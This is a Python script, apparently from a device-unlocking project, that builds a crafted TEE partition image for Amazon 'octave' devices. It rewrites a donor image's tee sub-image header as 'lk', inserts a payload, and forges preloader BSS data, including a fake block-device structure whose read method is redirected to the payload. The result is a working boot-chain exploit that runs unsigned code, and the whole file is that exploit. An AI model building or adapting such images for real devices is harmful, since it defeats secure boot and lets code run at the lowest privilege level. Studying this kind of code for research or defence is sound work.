#!/usr/bin/env python3
"""Build the crafted TEE image used by the donor-preloader untethered route.

It takes a donor octave TEE image (the ``tee1`` partition image with ``atf``
and ``tee`` sub-images) and a locally built preloader payload. It writes a new
partition image with the ``tee`` sub-image header changed to:

  * name = "lk"
  * memory_address = 0xFFFFFFFF (fall back to caller *addr, which is 0)
  * mode = 0
  * data_size = --data-size (default 0x102c04)

The donor TEE data up to data_size is copied as-is, then the payload goes in
at --payload-addr and a forged low-SRAM BSS blob fills --bss-start through
data_size. The ATF sub-image stays untouched so the donor preloader can
verify it.

The defaults for the low-SRAM layout and trigger geometry come from the tested
2021-03-26 octave preloader (the build with ``check_part_overlapped`` intact):

  payload at 0x101000, forged BSS at 0x102180..0x102c03,
  LK AR version u16 at 0x102180, bdev list head at 0x102188,
  g_dram_buf pointer at 0x102994, bootarg pointer at 0x102a0c,
  bdev struct base at 0x102a28 (read method at 0x102a48),
  DRAM_BUF 0x42000000.

If your own pre-2023 preloader is a different build, re-derive these values
from your preloader and pass the matching --... options, or edit the defaults
in a local copy. Never commit the output: it contains Amazon TEE bytes and is
built locally from your own inputs.

You need Python ``liblk`` and ``pyasn1`` (kaeru's utils/requirements.txt).
Run it in an environment where those are installed. No donor image or hash is
bundled here.
"""
from __future__ import annotations

import argparse
import hashlib
import struct
import sys
from pathlib import Path


def parse_int(value: str) -> int:
    return int(value, 0)


def find_partition(img, name: str):
    for key, part in img.partitions.items():
        if key.lower() == name.lower():
            return part
    return None


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--donor-tee", required=True, type=Path,
                    help="your own donor octave tee1/tee2 image with atf and tee sub-images")
    ap.add_argument("--payload", required=True, type=Path,
                    help="payload.bin built by untethered/build_payload.sh")
    ap.add_argument("--output", required=True, type=Path,
                    help="where to write the crafted tee1 image (local/private)")
    ap.add_argument("--expect-donor-sha256", default=None,
                    help="optional expected SHA256 of the donor tee image")
    ap.add_argument("--payload-addr", type=parse_int, default=0x00101000)
    ap.add_argument("--bss-start", type=parse_int, default=0x00102180)
    ap.add_argument("--data-size", type=parse_int, default=0x00102C04)
    ap.add_argument("--bdev-addr", type=parse_int, default=0x00102A28)
    ap.add_argument("--bdev-list-head", type=parse_int, default=0x00102188)
    ap.add_argument("--dram-ptr-addr", type=parse_int, default=0x00102994)
    ap.add_argument("--bootarg-ptr-addr", type=parse_int, default=0x00102A0C)
    ap.add_argument("--lk-version-addr", type=parse_int, default=0x00102180)
    ap.add_argument("--storage-size64-addr", type=parse_int, default=0x00102A20)
    ap.add_argument("--dram-buf", type=parse_int, default=0x42000000)
    ap.add_argument("--lk-version", type=parse_int, default=0x0001,
                    help="LK anti-rollback version to preserve in the forged BSS (default 0x0001)")
    args = ap.parse_args(argv)

    try:
        from liblk import LkImage
    except Exception as error:  # pragma: no cover - host environment check
        raise SystemExit(
            "liblk is required (install kaeru/utils/requirements.txt into your Python env): "
            f"{error}")

    donor = args.donor_tee.read_bytes()
    donor_sha = hashlib.sha256(donor).hexdigest()
    if args.expect_donor_sha256 and donor_sha != args.expect_donor_sha256.lower():
        raise SystemExit(f"donor tee sha256 {donor_sha} != expected {args.expect_donor_sha256}")
    payload = args.payload.read_bytes()
    if not payload:
        raise SystemExit("payload is empty")
    if args.payload_addr + len(payload) > args.bss_start:
        raise SystemExit(
            f"payload ({len(payload)} B at {args.payload_addr:#x}) overlaps forged BSS "
            f"at {args.bss_start:#x}")
    if args.data_size <= args.bss_start:
        raise SystemExit("data-size must be greater than bss-start")
    if args.bdev_addr < args.bss_start or args.bdev_addr + 0x28 > args.data_size:
        raise SystemExit("bdev-addr/its fields fall outside the forged BSS range")
    if not 0 <= args.lk_version <= 0xFFFF:
        raise SystemExit("lk-version must fit in 16 bits")

    img = LkImage(donor)
    atf = find_partition(img, "atf")
    tee = find_partition(img, "tee")
    if atf is None or tee is None:
        raise SystemExit("donor image must contain both 'atf' and 'tee' sub-images")
    if list(img.partitions.values())[0] is not atf or list(img.partitions.values())[1] is not tee:
        raise SystemExit("expected partition order atf then tee")

    orig_ser = b"".join(bytes(part) for part in img.partitions.values())
    if donor[:len(orig_ser)] != orig_ser:
        raise SystemExit("liblk round-trip did not reproduce the donor image prefix; "
                         "unsupported TEE image layout")

    if len(tee.data) < args.data_size:
        raise SystemExit(
            f"donor tee data is {len(tee.data)} B, smaller than --data-size {args.data_size:#x}")
    data = bytearray(tee.data[:args.data_size])
    data[args.payload_addr:args.payload_addr + len(payload)] = payload

    base = args.bss_start
    blob = bytearray(args.data_size - base)

    def poke(addr: int, value: int) -> None:
        if addr < base or addr + 4 > args.data_size:
            raise SystemExit(f"forged field {addr:#x} is outside BSS {base:#x}..{args.data_size:#x}")
        struct.pack_into("<I", blob, addr - base, value)

    # Preserve the LK anti-rollback version (stored as a u16 at 0x102180).
    if args.lk_version_addr < base or args.lk_version_addr + 2 > args.data_size:
        raise SystemExit("lk-version-addr is outside the forged BSS")
    struct.pack_into("<H", blob, args.lk_version_addr - base, args.lk_version)

    # bdev list head, DRAM buffer pointer, and readable dummy bootarg pointer.
    poke(args.bdev_list_head, args.bdev_addr)
    poke(args.dram_ptr_addr, args.dram_buf)
    poke(args.bootarg_ptr_addr, args.bss_start)
    # 64-bit size accumulator used by the preloader's block-device init.
    poke(args.storage_size64_addr, 0)
    poke(args.storage_size64_addr + 4, 0)
    # Forged block device: id, block size, zero bounce buffer (-> default
    # g_dram_buf bounce buffer), next, hijacked read method, write method.
    poke(args.bdev_addr + 0x00, 1)
    poke(args.bdev_addr + 0x04, 0x200)
    poke(args.bdev_addr + 0x08, 0x200)
    poke(args.bdev_addr + 0x14, 0)
    poke(args.bdev_addr + 0x1C, 0)
    poke(args.bdev_addr + 0x20, args.payload_addr | 1)  # Thumb entry
    poke(args.bdev_addr + 0x24, 0)

    data[base:args.data_size] = blob

    tee.data = bytes(data)             # updates header data_size
    tee.header.name = "lk"
    tee.header.memory_address = 0xFFFFFFFF
    tee.header.mode = 0

    serialized = b"".join(bytes(part) for part in img.partitions.values())
    if len(serialized) > len(donor):
        raise SystemExit(f"crafted image {len(serialized)} B exceeds donor image size {len(donor)} B")
    out = serialized + b"\0" * (len(donor) - len(serialized))
    args.output.write_bytes(out)

    # Re-parse and validate the exact bytes that will be written to tee1.
    check = LkImage(out)
    parts = list(check.partitions.values())
    if [p.header.name for p in parts] != ["atf", "lk"]:
        raise SystemExit(f"unexpected crafted partitions: {[p.header.name for p in parts]}")
    atf2, lk2 = parts
    if bytes(atf2.header) != bytes(atf.header) or bytes(atf2.data) != bytes(atf.data):
        raise SystemExit("ATF sub-image changed unexpectedly")
    h = lk2.header
    if h.name != "lk" or h.memory_address != 0xFFFFFFFF or h.mode != 0:
        raise SystemExit("crafted TEE header fields are wrong")
    if h.data_size != args.data_size:
        raise SystemExit(f"crafted data_size {h.data_size:#x} != {args.data_size:#x}")
    if bytes(lk2.data[args.payload_addr:args.payload_addr + len(payload)]) != payload:
        raise SystemExit("payload is missing from crafted TEE data")
    tee_hdr_size = tee.header.hdr_size if getattr(tee.header, "is_extended", False) and tee.header.hdr_size else 0x200
    if tee_hdr_size < 0x200:
        tee_hdr_size = 0x200
    tee_data_off = atf.end_offset + tee_hdr_size
    if struct.unpack_from("<H", out, tee_data_off + args.lk_version_addr)[0] != args.lk_version:
        raise SystemExit("LK version not embedded at expected offset")

    print(f"donor tee: {args.donor_tee} ({len(donor)} B) sha256 {donor_sha}")
    print(f"payload:   {args.payload} ({len(payload)} B) sha256 {hashlib.sha256(payload).hexdigest()}")
    print(f"crafted:   {args.output} ({len(out)} B) sha256 {hashlib.sha256(out).hexdigest()}")
    print(f"geometry:  payload={args.payload_addr:#x} bss={args.bss_start:#x}..{args.data_size:#x} "
          f"bdev={args.bdev_addr:#x} read={args.bdev_addr + 0x20:#x} lkver={args.lk_version:#06x}")
    print("CRAFTED_TEE_OK")
    return 0



if __name__ == "__main__":
    raise SystemExit(main())
